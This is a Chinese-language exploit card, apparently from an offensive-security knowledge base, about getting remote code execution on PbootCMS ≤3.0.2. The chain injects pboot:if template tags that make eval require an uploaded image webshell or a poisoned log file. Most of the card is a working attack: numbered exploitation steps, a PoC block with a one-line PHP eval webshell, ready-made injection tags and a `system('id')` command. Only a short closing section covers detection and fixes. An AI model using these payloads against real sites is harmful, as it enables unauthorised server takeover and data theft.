---
id: web-php-rce-pbootcms-require-avatar-upload-log-inclusion
title: PbootCMS ≤3.0.2 前台 pboot:if 表达式 require 包含上传头像图片/日志 getshell（require 未进黑名单 + decode_string 还原引号）
type: scenario
domain: web
path: web/php/file-inclusion
technique: pbootcms-iflabel-require-upload-image-log-include
tags:
- php
- pbootcms
- cms
- file-inclusion
- template-injection
- rce
- upload
- log-poisoning
- blacklist-bypass
cve: []
severity: critical
confidence: medium
affected_versions: PbootCMS ≤3.0.2（原文称 3.0.2 之前可配合头像上传 getshell、并在 3.0.2 环境实测 require 包含本地文件成功；3.0.3 起去除 if 条件引号的 html 解码、3.0.4 移除 decode_string 后不可行）
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V963
  verified_at: '2026-11-18T08:10:07+08:00'
  notes: 已对照原文全文与图05-10核对：require 未进黑名单、function_exists('require') 为 false、decode_string 的 stripcslashes+htmlspecialchars_decode(图10)、3.0.2 与 3.0.4 代码差异(图09)、3.0.2 环境 parserMemberLabel require 包含本地文件返回 phpinfo(图08)均一致；affected_versions 已按原文『3.0.2之前可配合上传、3.0.3/3.0.4不可行』修正表述。日志投毒细节原文未展开；未在本机复现。
url: /docs/web/php/file-inclusion/web-php-rce-pbootcms-require-avatar-upload-log-inclusion/
draft: false
kb_aliases:
- PbootCMS require 包含
- pboot:if require getshell
- PbootCMS 头像上传图片马
- decode_string 还原引号
- require 不在黑名单
- easytp5 parserMemberLabel
---

# 一句话结论

PbootCMS ≤3.0.2 的 `pboot:if` 标签条件会被拼进 `eval('if(...)')`，而黑名单只过滤了 `include` 没过滤 `require`；由于老版本在求值前用 `decode_string()` 对条件做 `htmlspecialchars_decode`（还原 `&quot;` 为 `"`），攻击者可以写 `{pboot:if(1)require "/path/to/upload.png";//)}sdfsd{/pboot:if}`，让 eval 执行 `require` 包含前台头像上传的图片马（或日志文件）中的 PHP 代码，实现前台 getshell。3.0.3 起去掉了引号的 html 解码、3.0.4 移除了 `decode_string`，该链路失效。

# 原理

- **sink 同上**：`ParserController::parserIfLabel()` 用 `/\{pboot:if\(([^}^\$]+)\)\}([\s\S]*?)\{\/pboot:if\}/` 取条件，执行 `eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}')`；条件里写 `1)require "...";//` 时，eval 变成 `if(1)require "...";//){$flag=...}`，`//` 注释掉尾部的 `){$flag=...}`，语法合法。
- **require 未进黑名单**：第三道黑名单（`$_GET[`、`file_put_contents`、`fwrite`、`phpinfo`、`eval`、`assert`、`system`、`include`、`request`…）里有 `include` 但**没有 `require`**；第二道函数名正则虽然能匹配 `require(` 这类形状，但后续判定是 `function_exists($value) && !in_array(...)`，`function_exists('require')` 为 false，所以不会置 `danger`；`require "路径"`（不带括号）本身也不满足「单词+可选字符+左括号」的形状。
- **引号还原**：请求参数会先经 `escape_string()` 的 `htmlspecialchars(..., ENT_QUOTES)`，`"` 被转成 `&quot;`；老版本在 `parserIfLabel()` 里先 `restorePreLabel()`，再 `$matches[1][$i] = decode_string($matches[1][$i])`，`decode_string()` 依次做 `stripcslashes()` 与 `htmlspecialchars_decode($string, ENT_QUOTES)`，把 `&quot;` 还原成 `"`，因此 `require "路径"` 的引号语法能成立。3.0.3 起这个引号解码被去掉，3.0.4 直接移除 `decode_string()`，还原不再发生，payload 失效。
- **包含目标一：前台头像上传**：默认模板的个人中心有头像上传，上传的图片只按图片存储、不剥离内容，路径在 `/static/upload/image/...` 可预测；`require` 一个图片文件时 PHP 会按 PHP 解析其中 `<?php ?>` 片段（不关心扩展名），于是图片马被当作代码执行。
- **包含目标二：日志文件**：若前台没有可用的上传口，`require` 也可以包含已投毒的日志（把 `<?php ... ?>` 写进 User-Agent/URI 等日志字段），或包含本地任意 PHP 文件；该 trick 借用了 easytp5 的思路。
- **日志变体的方法调用写法**：条件里用 `require \app\home\controller\ParserController::parserMemberLabel('/path')`，eval 本身运行在 `ParserController` 类作用域内，可以调用该类的私有方法；`parserMemberLabel()` 对不含 `{user:...}` 的输入原样返回，于是 `require` 相当于包含了括号里的路径字符串。该写法在原文 3.0.2 环境的请求中出现。
- **为何限定版本**：老版本过滤链较松且保留 `decode_string`；3.0.3/3.0.4 收紧了引号解码与函数，`require "..."` 的字符串语法无法再穿过实体化，需改用后续版本的另一条绕法。

# 触发条件

- PbootCMS ≤3.0.2（原文实测 3.0.2 之前可用；3.0.3/3.0.4 不可行），模板 `pboot:if` 条件进入 `eval`。
- 攻击者有可控的本地文件内容：前台会员头像上传（或任意图片上传口 / 可投毒的访问日志 / 已存在的本地 PHP 文件）。
- Web 进程对上传目录可读；上传文件路径可预测或可枚举。
- 若请求过滤已包含 `pboot:if → pboot@if` 的替换，需要把标签写成 `{pboot{user:password}:if(...)`，借 `parserMemberLabel()` 删除 `{user:password}` 后还原出 `{pboot:if(...)`（详见关联卡）。
- 条件中不能出现 `}`、`^`、`$`（第一道正则限制）。

# 利用步骤

1. 在个人中心上传图片马：文件内容为 `<?php @eval($_POST['pass']);?>`（或带 GIF/PNG 文件头），记录返回或可预测的上传路径，如 `/static/upload/image/<dir>/<name>.png`。
2. 构造标签：`{pboot:if(1)require "/var/www/html/static/upload/image/<dir>/<name>.png";//)}sdfsd{/pboot:if}`，作为可进入模板解析的参数/内容提交（3.0.2 若过滤会改写 `pboot:if`，改用 `{pboot{user:password}:if(1)require "...";//)}sdfsd{/pboot:if}`）。
3. 触发 `parserIfLabel()` 渲染：eval 执行 `require`，图片马被包含执行；用上传目录下同目的一行马连接或直接 `POST pass=system('id');`。
4. 无上传口时，先向访问日志写入含 PHP 代码的请求（UA/URI），再用日志变体 `{pboot{user:password}:if(1)require \app\home\controller\ParserController::parserMemberLabel('/var/log/nginx/access.log');//)}sdfsd{/pboot:if}` 包含日志（原文演示为包含本地 PHP 文件路径，日志路径需按目标替换）。
5. 验证命令/文件输出，随后清理上传文件。

# PoC

```text
# 头像上传图片马（内容示例）
<?php @eval($_POST['pass']);?>

# 包含上传图片的标签（图片路径按实际上传结果替换）
{pboot:if(1)require "/var/www/html/static/upload/image/xxxxxxx/1531651052463520.png";//)}sdfsd{/pboot:if}

# 过滤会改写 pboot:if 时使用还原形态
{pboot{user:password}:if(1)require "/var/www/html/static/upload/image/xxxxxxx/1531651052463520.png";//)}sdfsd{/pboot:if}

# 无上传口：包含日志（原文变体给的是本地 PHP 文件路径，日志路径按目标替换）
{pboot{user:password}:if(1)require \app\home\controller\ParserController::parserMemberLabel('/var/log/nginx/access.log');//)}sdfsd{/pboot:if}
```

原文在 3.0.2 环境确认 eval 拼出的语句为 `eval('if(' . '1)require "…png";//' . '){$flag="if";}…')`，并称上传图片链"完美符合预期"；日志/本地文件变体给出的是请求级验证，日志投毒细节原文未展开。

# 变体与关联

- 上传图片 + 模板包含的同类链：[[web-php-file-inclusion-jizhicms-message-template-upload-image-include-rce]]（模板路径指向上传图片后 include 编译）、[[web-php-file-inclusion-upload-jpg-script-tag-lfi]]。
- 日志包含：[[web-php-file-inclusion-php-error-log-poisoning-webshell]]、[[web-php-file-inclusion-session-poisoning-sess-file]]（无上传口时的替代内容来源）。
- 同 CMS 新旧版本绕法：[[web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass]]（3.0.4 搜索页 keyword 注入，`{pboot{user:password}:if` 还原 + `(sys.tem)`/`hex2bin` 函数名构造）；[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]]（3.1.2 前台参数 + 三元拼接绕 WAF/RASP）。
- 变体：`require` 可换 `require_once`（同样不在黑名单）；包含目标可换 session 文件、临时上传文件；若 `require` 被禁用可改回 `include` 的拆分/编码变形。
- 边界：3.0.3/3.0.4 已不可行；`open_basedir` 限制包含路径、上传内容被重写或图片目录禁止 PHP 解析（require 时扩展名无关，但内容清洗会破坏 payload）时不成立。

# 检测与防御

- 检测：模板/请求内容中出现 `require "`、`require \`、`{pboot:if` 与 `{pboot{user:` 组合、`;;//` 注释尾巴；`ParserController::parserMemberLabel(` 出现在非模板文件输入中。
- 检测：上传目录出现带 PHP 代码的图片；日志中出现 `<?php` 等 webshell 片段。
- 修复：升级到移除 `decode_string`/收紧引号解码的版本（3.0.3+），并对 `pboot:if` 条件做 AST 白名单；黑名单补上 `require/require_once` 只是临时措施。
- 加固：上传目录禁止脚本解析、上传内容重编码剥离 PHP 标签；日志文件不可被 Web 进程读取或做转义；`open_basedir` 限制模板 eval 可包含的路径；`disable_functions` 覆盖执行函数。
